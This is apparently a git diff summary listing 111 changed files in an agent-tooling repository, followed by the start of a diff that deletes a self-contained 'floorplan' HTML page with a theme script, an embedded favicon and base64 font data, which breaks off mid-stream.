# partial diff coverage: 8e503f72b7a6c296b551a650407f62fdd5ff0000...HEAD has 18824 diff lines across 111 files; showing the 20 largest files, 500 lines each, at most 50000 lines in all. Say "partial diff coverage" in any verdict read from this file.
# not shown whole: .agents/docs.md, .agents/plugins/bkit/hooks/bkit-gateguard.cjs, .agents/plugins/bkit/hooks/bkit-guardrails.cjs, .bkit/core/.bkit/prompts.md, .bkit/core/.bkit/README.md, .bkit/core/.bkit/templates.md, .bkit/core/.bkit/workflows.md, .bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts, .bkit/core/engine/audits/hooks/guardrails-tiers.test.ts, .bkit/core/engine/audits/repo/dogfood-templates.test.ts, .bkit/core/engine/audits/repo/readme-models.test.ts, .bkit/core/engine/audits/templates/settings-ask-rules.test.ts, .bkit/core/engine/checks/after/host-permissions.test.ts, .bkit/core/engine/checks/after/host-permissions.ts, .bkit/core/engine/checks/before/files.integration.test.ts, .bkit/core/engine/install/modules/opencode.integration.test.ts, .bkit/core/engine/install/shell-permissions.ts, .bkit/core/hooks/guardrails-advice.js, .bkit/core/hooks/guardrails-tiers.js, .bkit/friction.jsonl, .bkit/instructions.md, .bkit/prompts.md, .bkit/README.md, .bkit/templates.md, .bkit/templates/docs/areas.md, .bkit/version, .bkit/workflows.md, .claude/hooks/bkit-gateguard.cjs, .claude/hooks/bkit-guardrails.cjs, .codex/hooks/bkit-gateguard.cjs, .codex/hooks/bkit-guardrails.cjs, .cursor/agents/bkit-audit-generate.md, .cursor/agents/bkit-build-challenge-1.md, .cursor/agents/bkit-build-challenge-2.md, .cursor/agents/bkit-build-plan-current.md, .cursor/agents/bkit-build-plan-verify.md, .cursor/agents/bkit-debug-failure-diagnose.md, .cursor/agents/bkit-debug-failure-reproduce.md, .cursor/agents/bkit-debug-failure-soak.md, .cursor/agents/bkit-design-brainstorm-ideate-1.md, .cursor/agents/bkit-design-brainstorm-ideate-3.md, .cursor/agents/bkit-design-generate.md, .cursor/agents/bkit-design-organise.md, .cursor/agents/bkit-design-review-1.md, .cursor/agents/bkit-design-spike.md, .cursor/agents/bkit-design-update.md, .cursor/agents/bkit-plan-generate.md, .cursor/agents/bkit-plan-review-1.md, .cursor/agents/bkit-plan-review-2.md, .cursor/agents/bkit-plan-scope-check.md, .cursor/agents/bkit-plan-update.md, .cursor/agents/bkit-ship-deferred-sweep.md, .cursor/agents/bkit-utility-update-decisions.md, .cursor/agents/bkit-utility-update-deferrals.md, .cursor/agents/bkit-utility-update-failures.md, .cursor/agents/bkit-utility-update-knowledge.md, .cursor/agents/bkit-utility-update-roadmap.md, .cursor/agents/bkit-utility-update-tracker.md, .cursor/hooks/bkit-gateguard.cjs, .cursor/hooks/bkit-guardrails.cjs, .opencode/plugin/bkit-gateguard.js, .opencode/plugin/bkit-guardrails.js, .prettierignore, DETAILS.md, dist/checks/after/host-permissions.js, dist/install/shell-permissions.js, docs/architecture.md, docs/areas.md, docs/decisions.jsonl, docs/security.md, floorplan/.gitignore, floorplan/descriptions/engine.checks.json, floorplan/descriptions/engine.commands--2.json, floorplan/descriptions/engine.install.json, floorplan/descriptions/engine.json, floorplan/descriptions/engine.records.json, floorplan/descriptions/engine.render.json, floorplan/descriptions/engine.shared.json, floorplan/descriptions/ops.ci.json, floorplan/descriptions/ops.graph.json, floorplan/descriptions/ops.harvest.json, floorplan/descriptions/ops.json, floorplan/descriptions/tests.audit--3.json, floorplan/descriptions/tests.engine--4.json, floorplan/graph.json, floorplan/index.html, floorplan/licenses/Floorplan-LICENSE.txt, floorplan/licenses/inter-LICENSE.txt, floorplan/licenses/jetbrains-mono-LICENSE.txt, floorplan/README.md, floorplan/recent-work.json, floorplan/serve.mjs, scripts/gate/bkit-gate-changed.test.mjs, slop-scan.config.json

 .agents/docs.md                                    |     1 -
 .agents/plugins/bkit/hooks/bkit-gateguard.cjs      |     6 +
 .agents/plugins/bkit/hooks/bkit-guardrails.cjs     |    37 +-
 .bkit/README.md                                    |     2 +-
 .bkit/core/.bkit/README.md                         |     2 +-
 .bkit/core/.bkit/prompts.md                        |    82 +-
 .bkit/core/.bkit/providers.md                      |   132 +-
 .bkit/core/.bkit/templates.md                      |     2 +-
 .bkit/core/.bkit/workflows.md                      |     2 +-
 .../hooks/guardrails-parity.integration.test.ts    |    64 +-
 .../engine/audits/hooks/guardrails-tiers.test.ts   |   103 +-
 .../engine/audits/repo/dogfood-templates.test.ts   |    12 -
 .../core/engine/audits/repo/readme-models.test.ts  |     7 +-
 .../audits/templates/settings-ask-rules.test.ts    |     3 +-
 .../engine/checks/after/host-permissions.test.ts   |    26 +-
 .bkit/core/engine/checks/after/host-permissions.ts |     9 +-
 .../engine/checks/before/files.integration.test.ts |     6 +-
 .../install/modules/opencode.integration.test.ts   |     3 +-
 .../core/engine/install/shell-permissions.test.ts  |   158 +-
 .bkit/core/engine/install/shell-permissions.ts     |    80 +-
 .bkit/core/hooks/guardrails-advice.js              |     6 +
 .bkit/core/hooks/guardrails-tiers.js               |    31 +-
 .bkit/friction.jsonl                               |     4 +
 .bkit/instructions.md                              |   527 +-
 .bkit/prompts.md                                   |    82 +-
 .bkit/providers.md                                 |   132 +-
 .bkit/templates.md                                 |     2 +-
 .bkit/templates/docs/areas.md                      |     1 -
 .bkit/version                                      |    84 +-
 .bkit/workflows.md                                 |     2 +-
 .claude/hooks/bkit-gateguard.cjs                   |     6 +
 .claude/hooks/bkit-guardrails.cjs                  |    37 +-
 .claude/settings.json                              |   248 +-
 .codex/hooks/bkit-gateguard.cjs                    |     6 +
 .codex/hooks/bkit-guardrails.cjs                   |    37 +-
 .cursor/agents/bkit-audit-generate.md              |     2 +-
 .cursor/agents/bkit-build-challenge-1.md           |     2 +-
 .cursor/agents/bkit-build-challenge-2.md           |     2 +-
 .cursor/agents/bkit-build-plan-current.md          |     2 +-
 .cursor/agents/bkit-build-plan-verify.md           |     2 +-
 .cursor/agents/bkit-debug-failure-diagnose.md      |     2 +-
 .cursor/agents/bkit-debug-failure-reproduce.md     |     2 +-
 .cursor/agents/bkit-debug-failure-soak.md          |     2 +-
 .cursor/agents/bkit-design-brainstorm-ideate-1.md  |     2 +-
 .cursor/agents/bkit-design-brainstorm-ideate-3.md  |     2 +-
 .cursor/agents/bkit-design-generate.md             |     2 +-
 .cursor/agents/bkit-design-organise.md             |     2 +-
 .cursor/agents/bkit-design-review-1.md             |     2 +-
 .cursor/agents/bkit-design-spike.md                |     2 +-
 .cursor/agents/bkit-design-update.md               |     2 +-
 .cursor/agents/bkit-plan-generate.md               |     2 +-
 .cursor/agents/bkit-plan-review-1.md               |     2 +-
 .cursor/agents/bkit-plan-review-2.md               |     2 +-
 .cursor/agents/bkit-plan-scope-check.md            |     2 +-
 .cursor/agents/bkit-plan-update.md                 |     2 +-
 .cursor/agents/bkit-ship-deferred-sweep.md         |     2 +-
 .cursor/agents/bkit-utility-update-decisions.md    |     2 +-
 .cursor/agents/bkit-utility-update-deferrals.md    |     2 +-
 .cursor/agents/bkit-utility-update-failures.md     |     2 +-
 .cursor/agents/bkit-utility-update-knowledge.md    |     2 +-
 .cursor/agents/bkit-utility-update-roadmap.md      |     2 +-
 .cursor/agents/bkit-utility-update-tracker.md      |     2 +-
 .cursor/hooks/bkit-gateguard.cjs                   |     6 +
 .cursor/hooks/bkit-guardrails.cjs                  |    37 +-
 .opencode/opencode.json                            |   248 +-
 .opencode/plugin/bkit-gateguard.js                 |     6 +
 .opencode/plugin/bkit-guardrails.js                |    37 +-
 .prettierignore                                    |     6 -
 DETAILS.md                                         |     4 +-
 dist/checks/after/host-permissions.js              |     8 +-
 dist/install/shell-permissions.js                  |    73 +-
 docs/architecture.md                               |     2 +-
 docs/areas.md                                      |     1 -
 docs/decisions.jsonl                               |     4 +
 docs/security.md                                   |     2 +-
 floorplan/.gitignore                               |     2 -
 floorplan/README.md                                |    33 -
 floorplan/architecture.json                        |   294 -
 floorplan/descriptions/engine.checks.json          |    76 -
 floorplan/descriptions/engine.commands--1.json     |   164 -
 floorplan/descriptions/engine.commands--2.json     |    28 -
 floorplan/descriptions/engine.install.json         |   104 -
 floorplan/descriptions/engine.json                 |    24 -
 floorplan/descriptions/engine.records.json         |    28 -
 floorplan/descriptions/engine.render.json          |    20 -
 floorplan/descriptions/engine.shared.json          |    56 -
 floorplan/descriptions/ops.ci.json                 |    36 -
 floorplan/descriptions/ops.graph.json              |    44 -
 floorplan/descriptions/ops.harvest.json            |    12 -
 floorplan/descriptions/ops.json                    |    40 -
 floorplan/descriptions/payload.json                |   124 -
 floorplan/descriptions/templates.json              |   108 -
 floorplan/descriptions/tests.audit--1.json         |   164 -
 floorplan/descriptions/tests.audit--2.json         |   164 -
 floorplan/descriptions/tests.audit--3.json         |    28 -
 floorplan/descriptions/tests.engine--1.json        |   164 -
 floorplan/descriptions/tests.engine--2.json        |   164 -
 floorplan/descriptions/tests.engine--3.json        |   164 -
 floorplan/descriptions/tests.engine--4.json        |    84 -
 floorplan/descriptions/tests.json                  |   124 -
 floorplan/graph.json                               |     1 -
 floorplan/index.html                               | 10602 -------------------
 floorplan/licenses/Floorplan-LICENSE.txt           |    21 -
 floorplan/licenses/elkjs-LICENSE.txt               |   264 -
 floorplan/licenses/inter-LICENSE.txt               |    93 -
 floorplan/licenses/jetbrains-mono-LICENSE.txt      |    93 -
 floorplan/query.mjs                                |   292 -
 floorplan/recent-work.json                         |    26 -
 floorplan/serve.mjs                                |   659 --
 scripts/gate/bkit-gate-changed.test.mjs            |     2 +-
 slop-scan.config.json                              |    12 -
 111 files changed, 1997 insertions(+), 14747 deletions(-)

### floorplan/index.html
diff --git a/floorplan/index.html b/floorplan/index.html
deleted file mode 100644
index 97361a20e..000000000
--- a/floorplan/index.html
+++ /dev/null
@@ -1,10602 +0,0 @@
-<!doctype html>
-<html lang="en">
-<head>
-<meta charset="utf-8">
-<meta name="viewport" content="width=device-width, initial-scale=1">
-<script>
-/* Theme: runs before anything is drawn so the page never flashes the wrong colours. "auto" follows the device. */
-(() => {
-  const KEY = 'floorplan-theme', root = document.documentElement, mq = matchMedia('(prefers-color-scheme: light)');
-  let mem = 'auto';
-  const valid = (v) => v === 'auto' || v === 'light' || v === 'dark';
-  const get = () => { try { const v = localStorage.getItem(KEY); if (valid(v)) return v; } catch (e) {} return mem; };
-  const apply = () => {
-    const c = get();
-    root.setAttribute('data-theme', c === 'auto' ? (mq.matches ? 'light' : 'dark') : c);
-    window.dispatchEvent(new Event('floorplan-theme-change'));
-  };
-  apply();
-  if (mq.addEventListener) mq.addEventListener('change', apply); else if (mq.addListener) mq.addListener(apply);
-  addEventListener('storage', (e) => { if (e.key === KEY || e.key === null) apply(); }); // changed in another tab
-  window.floorplanTheme = { get, set: (c) => {
-    if (!valid(c)) return;
-    mem = c; try { localStorage.setItem(KEY, c); } catch (e) {}
-    root.classList.add('theme-switching'); apply();
-    requestAnimationFrame(() => requestAnimationFrame(() => root.classList.remove('theme-switching')));
-  } };
-})();
-</script>
-<title>bkit map</title>
-<link rel="icon" type="image/png" href="data:image/png;base64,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">
-<style>@font-face{font-family:"Inter";font-style:normal;font-display:swap;font-weight:100 900;unicode-range:U+0000-00FF,U+0131,U+0152-0153,U+02BB-02BC,U+02C6,U+02DA,U+02DC,U+0304,U+0308,U+0329,U+2000-206F,U+20AC,U+2122,U+2191,U+2193,U+2212,U+2215,U+FEFF,U+FFFD;src:url(data:font/woff2;base64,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